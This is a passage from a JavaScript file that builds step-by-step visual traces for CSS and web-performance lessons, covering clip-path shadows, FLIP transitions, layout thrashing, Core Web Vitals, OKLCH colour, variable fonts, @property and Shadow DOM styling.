                    note: "Rule 2: Matching vertex counts (`4 → 4`) lets CSS smoothly interpolate polygon coordinates instead of snapping discretely.",
                },
                {
                    stage: rowHTML("3. Alpha mask-image", [{ t: "mask-image: linear-gradient(to right, #000 calc(100% - 36px), transparent)", c: "is-done" }]),
                    note: "Rule 3: <code>mask-image</code> multiplies true alpha to <code>0</code>, dissolving overflow edges cleanly over any light, dark, or gradient background.",
                },
                {
                    stage: rowHTML("4. Aspect Media Crop", [{ t: "aspect-ratio: 1 / 1; object-fit: cover -> scales 1600x900 to 533x300 & crops +-116.5px", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Parent <code>drop-shadow</code>, equal-vertex <code>clip-path</code>, alpha <code>mask-image</code>, and <code>object-fit: cover</code> solve complex visual framing cleanly.",
                },
            ]);
        },
    };

    VIZ["q33-clip-drop-shadow"] = {
        title: "Beveled Card Shadow: Self-Clipped box-shadow vs Parent filter: drop-shadow()",
        legend: [["lg-out", "shadow sliced to 0px!"], ["lg-done", "true 45-deg beveled shadow"]],
        options: [
            { value: "parent-filter", label: "Optimal: Parent filter: drop-shadow() + Child clip-path" },
            { value: "same-node", label: "Baseline Bug: clip-path + box-shadow on Same Element" },
        ],
        build(opt = "parent-filter") {
            if (opt === "same-node") {
                return trace([
                    {
                        stage: rowHTML("1. Paint Stage", [{ t: ".bevel-card paints background + outer box-shadow (0 12px 24px)", c: "is-act" }]),
                        note: "Step 1: Browser prepares the element's rectangular <code>box-shadow</code> outside its border box.",
                    },
                    {
                        stage: rowHTML("2. Clip Stage", [{ t: "clip-path: polygon(...) discards ALL pixels outside the polygon!", c: "is-out" }]),
                        note: "Step 2: <code>clip-path</code> applies to the entire element output — slicing away 100% of the outer shadow!",
                    },
                    {
                        stage: rowHTML("Rendered Output", [{ t: "Beveled card renders completely flat with 0px of visible shadow!", c: "is-out" }]),
                        note: "Even switching <code>box-shadow</code> to <code>filter: drop-shadow()</code> on the SAME clipped node still gets clipped!",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Move filter: drop-shadow() one level up onto .bevel-shadow-wrap", c: "is-done" }]),
                        note: "<b>Conclusion.</b> An element with <code>clip-path</code> cannot paint pixels outside its own clip boundary.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Child Clips Shape", [{ t: ".bevel-card { clip-path: polygon(0 0, calc(100% - 16px) 0, 100% 16px, ...) }", c: "is-act" }]),
                    note: "Step 1: Inner <code>.bevel-card</code> cuts the clean 45-degree chamfered corner silhouette.",
                },
                {
                    stage: rowHTML("2. Parent Reads Alpha", [{ t: ".bevel-shadow-wrap { filter: drop-shadow(0 10px 20px rgb(0 0 0 / 0.55)) }", c: "is-act" }]),
                    note: "Step 2: Unclipped parent wrapper samples the composited alpha mask of its clipped child.",
                },
                {
                    stage: rowHTML("3. GPU Shader Output", [{ t: "Shadow follows the exact 45-degree diagonal bevel!", c: "is-done" }]),
                    note: "Step 3: Unlike rectangular <code>box-shadow</code>, <code>drop-shadow()</code> hugs the diagonal cut seamlessly.",
                },
                {
                    stage: rowHTML("Verified", [{ t: "Crisp chamfered surface + true contour elevation shadow", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Always separate <code>filter: drop-shadow()</code> (parent) from <code>clip-path</code> (child).",
                },
            ]);
        },
    };

    VIZ["t34-flip-and-thrashing"] = {
        title: "FLIP (First, Last, Invert, Play) 120fps Layout Transition & Thrash Avoidance",
        legend: [["lg-act", "2 upfront DOM reads"], ["lg-done", "120fps GPU compositor glide"]],
        build() {
            return trace([
                {
                    stage: layoutStageSVG(760, 134, "1. FIRST: Read first = card.getBoundingClientRect() -> (x: 20, y: 40)", [
                        { x: 40, y: 38, w: 150, h: 64, label: "First @ (20, 40)", state: "n-act" },
                    ]),
                    note: "<b>F (First):</b> Measure starting coordinates <code>(20, 40)</code> once while layout is clean.",
                },
                {
                    stage: layoutStageSVG(760, 134, "2. LAST: Append Card to Column 3 & Read last -> (x: 220, y: 40)", [
                        { x: 40, y: 38, w: 150, h: 64, label: "(old spot)", state: "n-idle" },
                        { x: 440, y: 38, w: 150, h: 64, label: "Last @ (220, 40)", state: "n-act" },
                    ]),
                    note: "<b>L (Last):</b> Mutate DOM to its final state immediately and read <code>last = (220, 40)</code> (`dx = 20 - 220 = -200px`).",
                },
                {
                    stage: layoutStageSVG(760, 134, "3. INVERT: Apply Instant transform: translate(-200px, 0) Before Paint!", [
                        { x: 40, y: 38, w: 150, h: 64, label: "Visually Back @ First!", state: "n-act" },
                        { x: 440, y: 38, w: 150, h: 64, label: "(Real DOM Box Already Here)", state: "n-idle" },
                    ]),
                    note: "<b>I (Invert):</b> Apply <code>translate(-200px, 0)</code> before the frame paints so the card visually starts at Column 1!",
                },
                {
                    stage: layoutStageSVG(760, 134, "4. PLAY: Animate transform -> translate(0, 0) Over 260ms on GPU (0 Reflows!)", [
                        { x: 240, y: 38, w: 150, h: 64, label: "Gliding @ 120fps...", state: "n-done" },
                        { x: 440, y: 38, w: 150, h: 64, label: "Target (0, 0)", state: "n-done" },
                    ]),
                    note: "<b>Conclusion.</b> FLIP pays 2 layout reads upfront at <code>t = 0ms</code> and runs the entire <code>260ms</code> motion on the GPU compositor with zero reflows.",
                },
            ]);
        },
    };

    VIZ["q34-layout-thrash-flip"] = {
        title: "DOM Loop Performance: Interleaved Read/Write Thrashing vs Batched Passes",
        legend: [["lg-out", "forced synchronous reflow!"], ["lg-done", "0 forced reflows"]],
        options: [
            { value: "batched", label: "Optimal: Read-All Pass -> Write-All Pass (0 Thrash)" },
            { value: "thrash", label: "Baseline: Interleaved offsetHeight + style.minHeight Loop" },
        ],
        build(opt = "batched") {
            if (opt === "thrash") {
                return trace([
                    {
                        stage: cellsHTML(["Iter 1: Read -> Write", "Iter 2: FORCED REFLOW!", "Iter 3: FORCED REFLOW!", "Iter 150: FORCED REFLOW!"], { 1: "is-out", 2: "is-out", 3: "is-out" }),
                        note: "Iter 1 writes <code>style.minHeight</code>, marking Layout dirty before Iter 2 starts.",
                    },
                    {
                        stage: rowHTML("Iter 2..150", [{ t: "Reading el.offsetHeight while dirty forces immediate synchronous C++ Layout!", c: "is-out" }]),
                        note: "JavaScript freezes 149 times inside the loop while the engine re-solves document geometry synchronously!",
                    },
                    {
                        stage: rowHTML("DevTools Flamechart", [{ t: "149 purple 'Forced reflow' triangles = 180ms main-thread block (poor INP!)", c: "is-out" }]),
                        note: "A single click handler blows nearly the entire <code>200ms</code> Core Web Vitals INP budget.",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Batch ALL reads into an array first, then perform ALL writes (or use CSS Grid!)", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Never interleave geometric DOM reads (<code>offsetHeight</code>, <code>getBoundingClientRect</code>) and style writes inside a loop.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("Phase 1: Read All (150x)", [{ t: "const heights = rows.map(r => r.firstElementChild.offsetHeight) -> 0 reflows!", c: "is-done" }]),
                    note: "Phase 1: Because zero styles were mutated during the read loop, layout stays clean and all 150 reads return from cached geometry!",
                },
                {
                    stage: rowHTML("Phase 2: Write All (150x)", [{ t: "rows.forEach((r, i) => r.lastElementChild.style.minHeight = heights[i] + 'px')", c: "is-act" }]),
                    note: "Phase 2: Pure writes dirty layout without reading it back synchronously.",
                },
                {
                    stage: rowHTML("End of Frame", [{ t: "Browser runs 1 single deferred Layout pass before Paint (~1.4ms total!)", c: "is-done" }]),
                    note: "Total main-thread time drops from <code>180ms</code> down to <code>~1.4ms</code> (`128×` faster!).",
                },
                {
                    stage: rowHTML("Zero-JS CSS Upgrade", [{ t: ".row-pair { display: grid; grid-template-columns: 1fr 1fr } -> 0 lines of JS!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Let CSS Grid equalize sibling heights natively, and strictly separate Read-All → Write-All whenever JS must measure DOM boxes.",
                },
            ]);
        },
    };

    VIZ["t35-containment-cwv"] = {
        title: "content-visibility: auto & Core Web Vitals (LCP, CLS, INP) Optimization",
        legend: [["lg-done", "eagerly rendered / 0 CLS"], ["lg-cmp", "deferred via content-visibility: auto"]],
        build() {
            return trace([
                {
                    stage: cellsHTML(
                        ["Ch 1 (Visible)", "Ch 2 (Visible)", "Ch 3 (Skipped!)", "Ch 4..50 (Skipped!)"],
                        { 0: "is-done", 1: "is-done", 2: "is-cmp", 3: "is-cmp" },
                        { 0: "rendered", 1: "rendered", 2: "auto 480px", 3: "auto 480px" }
                    ),
                    note: "Initial load: Chapters 1–2 render immediately; Chapters 3–50 have <code>content-visibility: auto; contain-intrinsic-size: auto 480px</code>, cutting layout from <code>390ms → 45ms</code>!",
                },
                {
                    stage: rowHTML("Ctrl+F & #hash Check", [{ t: "User searches 'Webhooks' in Ch 42 -> browser auto-renders Ch 42 & jumps cleanly!", c: "is-done" }]),
                    note: "Unlike JS virtual lists that remove DOM nodes, <code>content-visibility: auto</code> keeps all 50 chapters searchable via <code>Cmd/Ctrl + F</code>!",
                },
                {
                    stage: rowHTML("Scroll Memory (`auto`)", [{ t: "contain-intrinsic-size: auto 480px remembers real measured height -> 0px scroll jump!", c: "is-done" }]),
                    note: "Once scrolled past, the <code>auto</code> keyword caches each chapter's true height so scrolling back up never shifts the scrollbar.",
                },
                {
                    stage: rowHTML("CWV Triad", [
                        { t: "LCP: parallel <link> + <img fetchpriority='high'>", c: "is-done" },
                        { t: "CLS: width/height + size-adjust font", c: "is-done" },
                        { t: "INP: contain: content", c: "is-done" },
                    ]),
                    note: "<b>Conclusion.</b> CSS containment and <code>content-visibility: auto</code> slash layout cost on long documents while preserving native browser search and SEO.",
                },
            ]);
        },
    };

    VIZ["q35-cwv-containment"] = {
        title: "Fixing 3 Core Web Vitals Killers: @import Waterfall, CSS Hero & Async Slot CLS",
        legend: [["lg-out", "3.8s LCP / 0.24 CLS"], ["lg-done", "1.5s LCP / 0.00 CLS"]],
        options: [
            { value: "fast", label: "Optimal: Parallel <link> + <img fetchpriority='high'> + Reserved Slot" },
            { value: "slow", label: "Baseline: @import + background-image Hero + 0px Promo Div" },
        ],
        build(opt = "fast") {
            if (opt === "slow") {
                return trace([
                    {
                        stage: rowHTML("Bottleneck 1 (@import)", [{ t: "HTML -> app.css (RTT 1) -> discovers @import tokens.css (RTT 2)!", c: "is-out" }]),
                        note: "Chained <code>@import</code> inside CSS hides <code>tokens.css</code> from the HTML Preload Scanner, serializing downloads!",
                    },
                    {
                        stage: rowHTML("Bottleneck 2 (CSS Hero)", [{ t: ".hero { background-image: url(hero.avif) } -> hidden until Render Tree!", c: "is-out" }]),
                        note: "Browser doesn't even start fetching <code>hero.avif</code> until both CSS files finish and match <code>.hero</code> (`LCP = 3.8s`)!",
                    },
                    {
                        stage: rowHTML("Bottleneck 3 (Async Banner)", [{ t: "#promo-banner grows 0px -> 120px at t=900ms -> pushes <main> down (CLS=0.24)!", c: "is-out" }]),
                        note: "Unreserved async top slot fails Core Web Vitals CLS (`0.24 > 0.10`) in a single shift.",
                    },
                    {
                        stage: rowHTML("verdict", [{ t: "LCP = 3.8s (FAIL) | CLS = 0.24 (FAIL)", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Hiding critical assets inside CSS files and injecting unsized banners above the fold cripples Core Web Vitals.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("Fix 1: Parallel <link>s", [{ t: "Preload Scanner starts tokens.css, app.css, AND hero.avif at t = 0ms!", c: "is-done" }]),
                    note: "Step 1: Replacing <code>@import</code> with parallel <code>&lt;link rel=\"stylesheet\"&gt;</code> tags eliminates a full network RTT.",
                },
                {
                    stage: rowHTML("Fix 2: Real Hero <img>", [{ t: "<img fetchpriority='high' width='1600' height='680'> + Grid 1/1 text overlay", c: "is-done" }]),
                    note: "Step 2: Real HTML <code>&lt;img fetchpriority=\"high\"&gt;</code> downloads immediately from byte 1 (`LCP <= 1.5s`).",
                },
                {
                    stage: rowHTML("Fix 3: Reserved Promo Slot", [{ t: ".promo-slot { min-block-size: 120px; contain: layout } -> 0.00px shift!", c: "is-done" }]),
                    note: "Step 3: Reserving <code>min-block-size: 120px</code> holds exact vertical space before async injection arrives.",
                },
                {
                    stage: rowHTML("Verified CWV", [{ t: "LCP = 1.5s (GOOD)", c: "is-done" }, { t: "CLS = 0.00 (GOOD)", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Keep critical stylesheets and LCP images visible to the HTML Preload Scanner and pre-reserve async above-the-fold slots.",
                },
            ]);
        },
    };

    VIZ["t36-oklch-color-mix"] = {
        title: "Perceptual Color Science: Why HSL L=50% Lies vs Uniform OKLCH L=0.78",
        legend: [["lg-out", "12.9x luminance mismatch!"], ["lg-done", "uniform perceptual WCAG contrast"]],
        options: [
            { value: "oklch", label: "oklch(0.78 0.13 H) — Uniform Contrast Across All Hues" },
            { value: "hsl", label: "hsl(H 100% 50%) — Yellow 0.928 vs Blue 0.072 Luminance!" },
        ],
        build(opt = "oklch") {
            if (opt === "hsl") {
                return trace([
                    {
                        stage: barsHTML([93, 72, 21, 7], { 0: "is-out", 3: "is-out" }),
                        note: "All 4 bars have <b>identical <code>L = 50%</code> in HSL</b>: Yellow (<code>0.928</code>), Green (<code>0.715</code>), Red (<code>0.213</code>), Blue (<code>0.072</code>)!",
                    },
                    {
                        stage: rowHTML("Dark Card Test (#0f172a)", [{ t: "hsl(240 100% 50%) Blue = 1.9:1 contrast -> UNREADABLE FAIL!", c: "is-out" }]),
                        note: "Rotating `--hue` to `240` (blue) on dark mode produces unreadable dark-navy text.",
                    },
                    {
                        stage: rowHTML("Light Card Test (#ffffff)", [{ t: "hsl(60 100% 50%) Yellow = 1.07:1 contrast -> INVISIBLE FAIL!", c: "is-out" }]),
                        note: "Rotating `--hue` to `60` (yellow) on white mode produces unreadable neon-yellow text!",
                    },
                    {
                        stage: rowHTML("Gradient Mud Test", [{ t: "linear-gradient(90deg, #06b6d4, #f43f5e) dips through washed-out sRGB grey!", c: "is-out" }]),
                        note: "<b>Conclusion.</b> HSL lightness ignores human perception, breaking automated multi-hue token palettes.",
                    },
                ]);
            }
            return trace([
                {
                    stage: barsHTML([78, 78, 78, 78], { 0: "is-done", 1: "is-done", 2: "is-done", 3: "is-done" }),
                    note: "In <code>oklch(0.78 0.13 var(--hue))</code>, Amber (`80`), Emerald (`155`), Blue (`240`), and Violet (`305`) share <b>uniform perceptual lightness</b>!",
                },
                {
                    stage: rowHTML("Dual-Theme Token", [{ t: "--_fg: light-dark(oklch(0.36 0.13 var(--hue)), oklch(0.80 0.13 var(--hue)))", c: "is-done" }]),
                    note: "Pairing <code>oklch()</code> with <code>light-dark()</code> guarantees WCAG AA contrast across all 360 hue angles in both light and dark modes!",
                },
                {
                    stage: rowHTML("Derived Tint & Border", [{ t: "color-mix(in oklch, var(--_fg) 14%, transparent) -> deletes --rgb triplets!", c: "is-done" }]),
                    note: "<code>color-mix()</code> and relative <code>oklch(from var(--brand) calc(l + 0.06) c h)</code> derive hover/alpha variants from 1 single token.",
                },
                {
                    stage: rowHTML("Vibrant Gradient", [{ t: "linear-gradient(in oklch 90deg, #06b6d4, #f43f5e) -> rich midtones, 0 grey mud", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Build modern design-system palettes in <code>oklch()</code> with <code>color-mix()</code> and <code>light-dark()</code>.",
                },
            ]);
        },
    };

    VIZ["q36-oklch-palette"] = {
        title: "Single-Token Status Pill Generator: HSL Failure vs OKLCH + light-dark()",
        legend: [["lg-out", "contrast failure"], ["lg-done", "passes WCAG AA in Light & Dark"]],
        options: [
            { value: "oklch", label: "Optimal: light-dark(oklch(0.36...), oklch(0.80...)) + color-mix" },
            { value: "hsl", label: "Baseline: hsl(var(--hue) 85% 50%)" },
        ],
        build(opt = "oklch") {
            if (opt === "hsl") {
                return trace([
                    {
                        stage: cellsHTML(["H=155 Green", "H=80 Yellow (FAIL light!)", "H=240 Blue (FAIL dark!)", "H=305 Purple"], { 1: "is-out", 2: "is-out" }),
                        note: "Fixing <code>50%</code> HSL lightness fails WCAG AA on Blue in dark mode and on Yellow/Green in light mode.",
                    },
                    {
                        stage: rowHTML("Triplet Boilerplate", [{ t: "Forced to maintain --info-r, --info-g, --info-b just for 14% alpha fill!", c: "is-out" }]),
                        note: "Legacy `rgba(var(--rgb), 0.14)` breaks whenever a consumer passes a hex or named color.",
                    },
                    {
                        stage: rowHTML("Manual Per-Hue Overrides", [{ t: "Requires hand-tuning 8 separate light/dark overrides for 4 status tones", c: "is-out" }]),
                        note: "Non-uniform HSL destroys algorithmic palette generation.",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Switch to perceptual oklch() + light-dark() + color-mix()", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Never rotate raw HSL hues at fixed lightness for accessible text badges.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Single Public Input", [{ t: ".status-pill[data-tone='info'] { --hue: 240 } (155, 80, 240, 305)", c: "is-act" }]),
                    note: "Step 1: Each semantic tone sets only a single hue angle <code>--hue</code>.",
                },
                {
                    stage: rowHTML("2. Perceptual Foreground", [{ t: "--_fg: light-dark(oklch(0.36 0.13 var(--hue)), oklch(0.80 0.13 var(--hue)))", c: "is-done" }]),
                    note: "Step 2: <code>L = 0.36</code> on white and <code>L = 0.80</code> on dark slate pass <code>&gt;= 5.5:1</code> contrast across every hue!",
                },
                {
                    stage: rowHTML("3. Automatic Surface & Rim", [{ t: "bg: color-mix(in oklch, var(--_fg) 14%, transparent); border: 32% mix", c: "is-done" }]),
                    note: "Step 3: Background fill (`14%`) and border (`32%`) derive directly from <code>--_fg</code>.",
                },
                {
                    stage: cellsHTML(["Healthy (155): PASS", "Degraded (80): PASS", "Syncing (240): PASS", "Canary (305): PASS"], { 0: "is-done", 1: "is-done", 2: "is-done", 3: "is-done" }),
                    note: "<b>Conclusion.</b> One 10-line CSS rule generates infinite accessible status tones across Light and Dark themes.",
                },
            ]);
        },
    };

    VIZ["t37-variable-fonts-scale"] = {
        title: "Variable Font Continuous Axes, Faux-Bold Prevention & unicode-range Shards",
        legend: [["lg-done", "crisp vector / lazy shard"], ["lg-out", "faux-bold smear / 195KB monolith"]],
        build() {
            return trace([
                {
                    stage: rowHTML("1. @font-face Range", [{ t: "font-weight: 100 900; -> unlocks any weight (380, 540, 650) from 1 WOFF2!", c: "is-done" }]),
                    note: "Declaring the full <code>100 900</code> range prevents browser faux-bold smearing and replaces 6 static files with 1 variable WOFF2.",
                },
                {
                    stage: rowHTML("2. Zero-Reflow Grade", [{ t: "Custom 'GRAD' axis (or ::after bold-width reservation) -> 0px nav tab shift!", c: "is-done" }]),
                    note: "Optical Grade thickens strokes without widening horizontal character advance boxes.",
                },
                {
                    stage: rowHTML("3. OpenType Digits", [{ t: "font-variant-numeric: tabular-nums slashed-zero -> steady prices & clear 0 vs O", c: "is-done" }]),
                    note: "<code>tabular-nums</code> locks digits <code>0–9</code> to equal widths so live telemetry counters never vibrate sideways.",
                },
                {
                    stage: cellsHTML(["Latin Shard (24KB): DOWNLOADED", "Greek Shard (16KB): 0 req", "Cyrillic Shard (19KB): 0 req"], { 0: "is-done", 1: "is-dim", 2: "is-dim" }),
                    note: "<b>Conclusion.</b> Splitting variable fonts by <code>unicode-range</code> cuts initial English font download by ~85% while supporting global scripts on demand.",
                },
            ]);
        },
    };

    VIZ["q37-var-font-axes"] = {
        title: "Variable Font Debugging: Single-Weight Faux-Bold Bug vs 100 900 + Zero-Jitter Tab",
        legend: [["lg-out", "faux-bold smear + 6px shift"], ["lg-done", "true vector weight + 0px shift"]],
        options: [
            { value: "clean", label: "Optimal: font-weight: 100 900 + ::after Width Reservation" },
            { value: "faux", label: "Baseline Bug: @font-face { font-weight: 400 } + Active 700" },
        ],
        build(opt = "clean") {
            if (opt === "faux") {
                return trace([
                    {
                        stage: rowHTML("@font-face Bug", [{ t: "src: url('inter-var.woff2'); font-weight: 400; (missing 100 900 range!)", c: "is-out" }]),
                        note: "Listing single <code>font-weight: 400</code> tells the browser this file ONLY supports weight 400!",
                    },
                    {
                        stage: rowHTML("Heading Render", [{ t: "h2 { font-weight: 700 } -> Browser algorithmically double-stamps 400 (FAUX BOLD)!", c: "is-out" }]),
                        note: "Despite downloading a variable font, every bold heading renders blurry synthetic faux-bold smears!",
                    },
                    {
                        stage: rowHTML("Nav Tab Click", [{ t: ".tab.is-active { font-weight: 700 } widens 'Overview' +6px -> shifts 'Clusters'!", c: "is-out" }]),
                        note: "Changing weight on horizontal flex items shifts every sibling tab sideways on click.",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Declare font-weight: 100 900 + font-synthesis: none + reserve bold box width", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Variable fonts require two-number range descriptors (<code>100 900</code>) inside <code>@font-face</code>.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Range Descriptor", [{ t: "@font-face { font-weight: 100 900; font-display: swap }", c: "is-done" }]),
                    note: "Step 1: Two-value <code>100 900</code> unlocks true designer-drawn vector interpolation across every weight.",
                },
                {
                    stage: rowHTML("2. Ban Faux Synthesis", [{ t: "font-synthesis: none -> guarantees zero algorithmic smearing", c: "is-done" }]),
                    note: "Step 2: <code>font-synthesis: none</code> prevents accidental faux bold or faux oblique distortion.",
                },
                {
                    stage: rowHTML("3. Zero-Jitter Tab Cell", [{ t: ".nav-tab::after { content: attr(data-label) / ''; font-weight: 650; block-size: 0 }", c: "is-done" }]),
                    note: "Step 3: Invisible 0-height <code>650</code>-weight <code>::after</code> pre-reserves the exact bold width from frame 1!",
                },
                {
                    stage: rowHTML("Active Tab Toggle", [{ t: "450 -> 650 weight transition causes 0.00px horizontal shift on neighbor tabs!", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Full variable axis ranges plus bold-box reservation keep navigation typography crisp and rock-steady.",
                },
            ]);
        },
    };

    VIZ["t38-at-property-tokens"] = {
        title: "Houdini @property Type Registration & 3-Tier Design Token Architecture",
        legend: [["lg-done", "typed & smoothly interpolated"], ["lg-act", "semantic theme switch"]],
        build() {
            return trace([
                {
                    stage: rowHTML("1. @property Registration", [{ t: "@property --border-angle { syntax: '<angle>'; inherits: false; initial-value: 0deg }", c: "is-act" }]),
                    note: "Registering <code>&lt;angle&gt;</code> turns an untyped string token into an interpolatable numeric angle, while <code>inherits: false</code> skips subtree re-cascade!",
                },
                {
                    stage: rowHTML("2. Tier 1 (Primitives)", [{ t: "--p-slate-50: #f8fafc | --p-slate-900: #0f172a | --p-teal-400: #2dd4bf", c: "is-done" }]),
                    note: "Tier 1 Primitives hold raw palette options — components <b>never</b> reference Tier 1 directly!",
                },
                {
                    stage: rowHTML("3. Tier 2 (Semantics)", [{ t: "--surface-panel: light-dark(var(--p-slate-50), var(--p-slate-900))", c: "is-act" }]),
                    note: "Tier 2 Semantic tokens map intent — switching themes remaps ONLY Tier 2!",
                },
                {
                    stage: rowHTML("4. Tier 3 (Components)", [{ t: ".ds-panel { background: var(--panel-bg, var(--surface-panel)) }", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Three-tier token indirection re-themes 200 components without editing component CSS, while <code>@property</code> enables gradient/counter motion.",
                },
            ]);
        },
    };

    VIZ["q38-typed-gradient-spin"] = {
        title: "Rotating Conic-Gradient Border: Untyped Snap vs @property --border-angle",
        legend: [["lg-out", "frozen discrete 50% snap!"], ["lg-done", "smooth 0..360deg GPU interpolation"]],
        options: [
            { value: "typed", label: "Optimal: @property --border-angle (<angle>, inherits: false)" },
            { value: "untyped", label: "Baseline Bug: Untyped --border-angle: 0deg -> 360deg" },
        ],
        build(opt = "typed") {
            if (opt === "untyped") {
                return trace([
                    {
                        stage: rowHTML("Untyped Token", [{ t: "--border-angle: 0deg (parsed as opaque string '0deg', NOT an angle!)", c: "is-out" }]),
                        note: "Without <code>@property</code>, CSS treats custom propertiesinside <code>conic-gradient()</code> as un-interpolatable strings.",
                    },
                    {
                        stage: cellsHTML(["t=0%: '0deg'", "t=49%: '0deg'", "t=50%: SNAPS to '360deg'!", "t=100%: '360deg'"], { 1: "is-out", 2: "is-out" }),
                        note: "Discrete animation snaps at <code>50%</code> from <code>0deg</code> directly to <code>360deg</code>!",
                    },
                    {
                        stage: rowHTML("Visual Output", [{ t: "0deg === 360deg on a circle -> border appears 100% FROZEN!", c: "is-out" }]),
                        note: "Because <code>0deg</code> and <code>360deg</code> render identically, zero rotation is visible on screen!",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Register @property --border-angle with syntax: '<angle>' and inherits: false", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Animating custom properties inside gradients or counters requires Houdini <code>@property</code> registration.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Register <angle>", [{ t: "@property --border-angle { syntax: '<angle>'; inherits: false; initial-value: 0deg }", c: "is-act" }]),
                    note: "Step 1: Browser now knows <code>--border-angle</code> is a typed angle and avoids cascading updates to child nodes.",
                },
                {
                    stage: cellsHTML(["0ms: 0deg", "1000ms: 90deg", "2000ms: 180deg", "3000ms: 270deg", "4000ms: 360deg"], { 0: "is-done", 1: "is-done", 2: "is-done", 3: "is-done", 4: "is-done" }),
                    note: "Step 2: <code>@keyframes</code> interpolates smoothly through every degree around the card perimeter!",
                },
                {
                    stage: rowHTML("3. Wrapper-Free Border", [{ t: "linear-gradient(#11151a) padding-box, conic-gradient(from var(--border-angle)...) border-box", c: "is-done" }]),
                    note: "Step 3: Dual <code>padding-box</code> + <code>border-box</code> backgrounds with <code>border: 1.5px solid transparent</code> draw the rim with zero extra DOM divs.",
                },
                {
                    stage: rowHTML("Reduced-Motion Guard", [{ t: "Wrapped in @media (prefers-reduced-motion: no-preference) -> calm static rim when reduced", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Typed <code>@property</code> with <code>inherits: false</code> unlocks smooth, low-overhead gradient and integer counter animations.",
                },
            ]);
        },
    };

    VIZ["t39-shadow-dom-architecture"] = {
        title: "Shadow DOM Style Firewall: What Stops vs What Crosses #shadow-root",
        legend: [["lg-out", "blocked at shadow boundary"], ["lg-done", "intentional public contract"]],
        build() {
            return trace([
                {
                    stage: panesHTML([
                        { title: "Outer Global CSS", items: [{ text: "button { background: red }", cls: "is-out" }, { text: ".title { font-size: 40px }", cls: "is-out" }] },
                        { title: "Inside <acme-alert> #shadow-root", items: [{ text: "Internal <button> UNTOUCHED!", cls: "is-done" }, { text: "Internal .title UNTOUCHED!", cls: "is-done" }] },
                    ]),
                    note: "Firewall Rule 1: Global tag and class selectors stop dead at the <code>#shadow-root</code> boundary — zero accidental leaks in or out!",
                },
                {
                    stage: rowHTML("Pierces Cleanly #1", [{ t: "Inherited properties & --custom-properties (acme-alert { --alert-accent: #2dd4bf })", c: "is-done" }]),
                    note: "Contract 1: Inherited typography and CSS <code>--custom-properties</code> flow straight through into Shadow DOM naturally!",
                },
                {
                    stage: rowHTML("Pierces Cleanly #2", [{ t: "<button part='dismiss'> styled externally via acme-alert::part(dismiss)", c: "is-done" }]),
                    note: "Contract 2: <code>::part(dismiss)</code> styles ONLY internal nodes explicitly published via <code>part=\"dismiss\"</code>.",
                },
                {
                    stage: rowHTML("Mandatory :host Guard", [{ t: ":host { display: flex } + :host([hidden]) { display: none !important } + adoptedStyleSheets", c: "is-done" }]),
                    note: "<b>Conclusion.</b> Shadow DOM + <code>adoptedStyleSheets</code> + <code>--tokens</code> + <code>::part()</code> + <code>:host([hidden])</code> build bulletproof design-system primitives.",
                },
            ]);
        },
    };

    VIZ["q39-shadow-encapsulation"] = {
        title: "Web Component Bug: Broken <acme-alert hidden> vs :host([hidden]) + ::part()",
        legend: [["lg-out", "hidden broken / unstylable"], ["lg-done", "encapsulated & hidden-safe"]],
        options: [
            { value: "guarded", label: "Optimal: :host([hidden]) { display:none !important } + part='dismiss'" },
            { value: "bug", label: "Baseline Bug: Bare :host { display: flex }" },
        ],
        build(opt = "guarded") {
            if (opt === "bug") {
                return trace([
                    {
                        stage: rowHTML("Shadow Stylesheet", [{ t: ":host { display: flex; gap: 12px }", c: "is-act" }]),
                        note: "Component author sets <code>:host { display: flex }</code> so the custom element lays out horizontally.",
                    },
                    {
                        stage: rowHTML("App Consumer Writes", [{ t: "<acme-alert hidden>Quota warning</acme-alert>", c: "is-act" }]),
                        note: "Consumer adds standard HTML <code>hidden</code> expecting the alert to disappear.",
                    },
                    {
                        stage: rowHTML("Cascade Surprise!", [{ t: "Author :host { display: flex } BEATS User-Agent [hidden] { display: none } -> STILL VISIBLE!", c: "is-out" }]),
                        note: "Because Author styles beat User-Agent styles, <code>:host { display: flex }</code> overrides <code>[hidden]</code> and leaves the closed alert on screen!",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Add :host([hidden]) { display: none !important } to every custom element!", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Every Shadow DOM stylesheet declaring <code>:host { display: ... }</code> must explicitly honor <code>:host([hidden])</code>.",
                    },
                ]);
            }
            return trace([
                {
                    stage: rowHTML("1. Honor [hidden]", [{ t: ":host([hidden]) { display: none !important } -> <acme-alert hidden> vanishes!", c: "is-done" }]),
                    note: "Step 1: Explicit <code>:host([hidden])</code> restores native HTML <code>hidden</code> semantics cleanly.",
                },
                {
                    stage: rowHTML("2. Token Theming", [{ t: "acme-alert { --alert-accent: #2dd4bf } -> pierces shadow root cleanly", c: "is-done" }]),
                    note: "Step 2: Semantic custom properties theme colors and spacing without exposing internal DOM tags.",
                },
                {
                    stage: rowHTML("3. Authorized Part Hook", [{ t: "acme-alert::part(dismiss) { border-radius: 999px } -> styles <button part='dismiss'>", c: "is-done" }]),
                    note: "Step 3: <code>::part(dismiss)</code> lets consumers customize the button shape while internal wrappers stay free to refactor.",
                },
                {
